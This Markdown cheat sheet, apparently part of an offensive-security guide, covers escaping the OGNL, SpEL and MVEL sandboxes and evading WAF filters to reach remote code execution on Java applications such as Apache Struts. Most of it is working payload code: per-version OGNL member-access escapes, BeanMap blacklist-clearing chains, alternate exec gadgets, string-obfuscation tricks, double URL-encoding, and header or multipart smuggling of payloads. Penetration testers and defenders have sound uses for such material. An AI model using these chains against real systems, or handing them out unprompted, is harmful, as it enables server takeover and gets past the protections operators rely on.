# WAF, sandbox & filter bypass

Two distinct walls stand between `7*7` and RCE: the **engine sandbox** (OGNL
`_memberAccess` + excluded lists, SpEL `SimpleEvaluationContext`, MVEL
`SecureFilteringClassLoader`) and a **WAF / app blacklist** that matches payload strings.
This file is the escape ladder for both. Legend: `‹…›` placeholder · `▸` technique ·
`⚑` gotcha · `★` high-signal.

---

## Part 1 — OGNL member-access sandbox (across Struts versions)

The OGNL sandbox evolved; the working escape depends on the Struts version. Confirm the
version (error pages, `/struts/‹anything›`, jar fingerprints) then pick the row.

| Struts range | Escape | Shape |
|--------------|--------|-------|
| < 2.3.15 | flip `allowStaticMethodAccess` | `#_memberAccess["allowStaticMethodAccess"]=true` |
| 2.3.15–2.3.20 | reflect the private field | `#m=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess');#m.setAccessible(true);#m.set(#_memberAccess,true)` |
| 2.3.20–2.3.24 / 2.5.2 | swap the whole object ★ | `#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` |
| 2.3.24.1–2.3.31 / 2.5.2–2.5.10 | DEFAULT_MEMBER_ACCESS **+** clear excluded lists ★ | S2-045 chain: `#ognlUtil.getExcludedPackageNames().clear();#ognlUtil.getExcludedClasses().clear()` |
| 2.5.12–2.5.29 | BeanMap reflective bypass ★ | reflect into `memberAccess` via `commons.collections.BeanMap`, `put("excludedClasses",emptyset)` |

### ▸ The three building blocks

**Reach `OgnlUtil` through the container** (to edit the blacklists):
```
(#container=#context['com.opensymphony.xwork2.ActionContext.container'])
.(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))
```

**Clear the excluded classes/packages:**
```
.(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear())
.(#ognlUtil.setExcludedClasses('')).(#ognlUtil.setExcludedPackageNames(''))   // S2-057 setter form
```

**BeanMap reflective bypass** (modern, when direct `_memberAccess` edits are blocked):
```
(#bean=#instancemanager.newInstance("org.apache.commons.collections.BeanMap"))
.(#bean.setBean(#stack)).(#ctx=#bean.get("context")).(#bean.setBean(#ctx))
.(#macc=#bean.get("memberAccess")).(#bean.setBean(#macc))
.(#emptyset=#instancemanager.newInstance("java.util.HashSet"))
.(#bean.put("excludedClasses",#emptyset)).(#bean.put("excludedPackageNames",#emptyset))
```

### ▸ Gadget diversity when `Runtime`/`ProcessBuilder` stay blacklisted
Even after clearing lists, some deployments keep `java.lang.ProcessBuilder` excluded. Reach
exec through a different class:
```
freemarker.template.utility.Execute        (.exec({"id"}))
javax.script.ScriptEngineManager           (.getEngineByName("js").eval("..."))
groovy.lang.GroovyShell                     (.evaluate("'id'.execute()"))
java.lang.ProcessImpl                        (static start, low-level)
```

---

## Part 2 — SpEL sandbox (`SimpleEvaluationContext`)

If `T(java.lang.Math).random()` throws `EL1005E` (type not found) but `7*7` works, you're
in a **`SimpleEvaluationContext`** — no `T(...)`, no `new`, no bean resolution. Escapes:

- **▸ Root-object gadget.** Navigate properties of the root object to reach a `Class`,
  `ClassLoader`, or an object with a dangerous method already on the context.
- **▸ `@bean` reference (if a BeanResolver is still wired)** — common in Spring Security
  web contexts: `@environment`, `@systemProperties`, or an app bean with an exec-like method.
- **▸ `getClass().forName(...)` from any reachable object.** `SimpleEvaluationContext`
  blocks `T(...)` but property/method access on existing objects may still reach
  `''.getClass().forName('java.lang.Runtime')` if method access isn't fully restricted.
- **▸ Compiler-mode bypass (CVE-2026-59283).** When the SpEL compiler is active, the
  compiled evaluation path skipped a guard under `SimpleEvaluationContext` — a payload that
  errors interpreted may succeed compiled. Try both; note the context in your report.

⚑ If the context is a true, up-to-date `SimpleEvaluationContext` with no bean resolver and
no gadget on the root, SpEL injection may be **limited to property read / DoS**, not RCE.
Report the realistic ceiling (e.g. the DoS CVEs: unbounded exponentiation / recursion).

---

## Part 3 — MVEL sandbox

- Most embeddings run **no** sandbox → direct `Runtime` (`05` M1).
- When `SecureFilteringClassLoader` is enabled it only gates `loadClass()`; reference
  **already-instantiated** classes to skip it: `System.getProperty(...)`, `Runtime` (if
  resolvable), objects already in scope.

---

## Part 4 — WAF / keyword / character blacklist evasion (engine-agnostic)

The engine ran the math; now a WAF or app regex is matching your RCE tokens. Break the
signature without changing the semantics.

**▸ String concatenation ★.** Split any banned keyword (`Runtime`, `exec`, `ProcessBuilder`).
```
OGNL:  @java.lang.Run'+'time@getRuntime()
SpEL:  T(java.lang.' + 'Runtime)              '' + 'java.lang.Runtime'
```

**▸ Char-code / byte-array string building ★.** Spell the word with no letters present.
```
SpEL: new String(new byte[]{105,100})                            → "id"
SpEL: T(java.lang.Character).toString(105)+T(...).toString(100)  → "id"
OGNL: new java.lang.String(new char[]{105,100})
```

**▸ Reflection instead of literal class token ★.** Dodge `T(java.lang.Runtime)` signatures.
```
''.getClass().forName('java.'+'lang.Runtime').getMethod('getRuntime').invoke(null).exec('id')
```

**▸ OGNL unicode escapes for structural chars.** `#`=`#`, `@`=`@`, `%`=`%`.
```
#_memberAccess        @java.lang.Runtime@getRuntime()
```

**▸ Case / whitespace / inline noise.** SpEL and OGNL tolerate spacing; WAF regexes often don't.
```
%{ ( #_memberAccess = @ognl.OgnlContext@DEFAULT_MEMBER_ACCESS ) }
```

**▸ Double / mixed URL-encoding (path & namespace) ★.** Edge proxy decodes once, Struts again.
```
%2524%257B(111*111)%257D        →  ${(111*111)}
%25%37%42 …                      (encode the braces/at-signs the WAF keys on)
```

**▸ Alternate exec gadget to miss keyword rules ★.**
```
freemarker.template.utility.Execute    javax.script.ScriptEngineManager    groovy.lang.GroovyShell
```

**▸ Array/collection-literal arg building.** Avoid the quoted-string arg the WAF flags.
```
exec(new String[]{T(java.lang.Character).toString(105),T(java.lang.Character).toString(100)})
```

**▸ HTTP-layer smuggling of the payload.** Split across the header channel (S2-045 uses the
`Content-Type` header, which many body-only WAFs don't inspect), or across duplicate
case-variant params (the S2-066/067 upload trick). Put OGNL where the WAF isn't looking.

**▸ Null-byte / padding in multipart (S2-046).** Append `\x00b` after the OGNL in a
`filename` to satisfy the parser while the expression still evaluates.

---

## Order of operations

1. **Confirm eval** (`7*7`) — before any evasion.
2. **Fingerprint the sandbox** (`T(...)` / `#_memberAccess` / a plain `Runtime`).
3. **Clear the sandbox** (Part 1/2/3 for the engine + version).
4. **Only then** layer WAF evasion (Part 4) on the *working* chain — don't obfuscate a
   payload that the sandbox would reject anyway.

> Working per-CVE chains: `08-payloads-and-cheatsheet.md`. Impact once you're through:
> `07-exploitation-and-impact.md`.
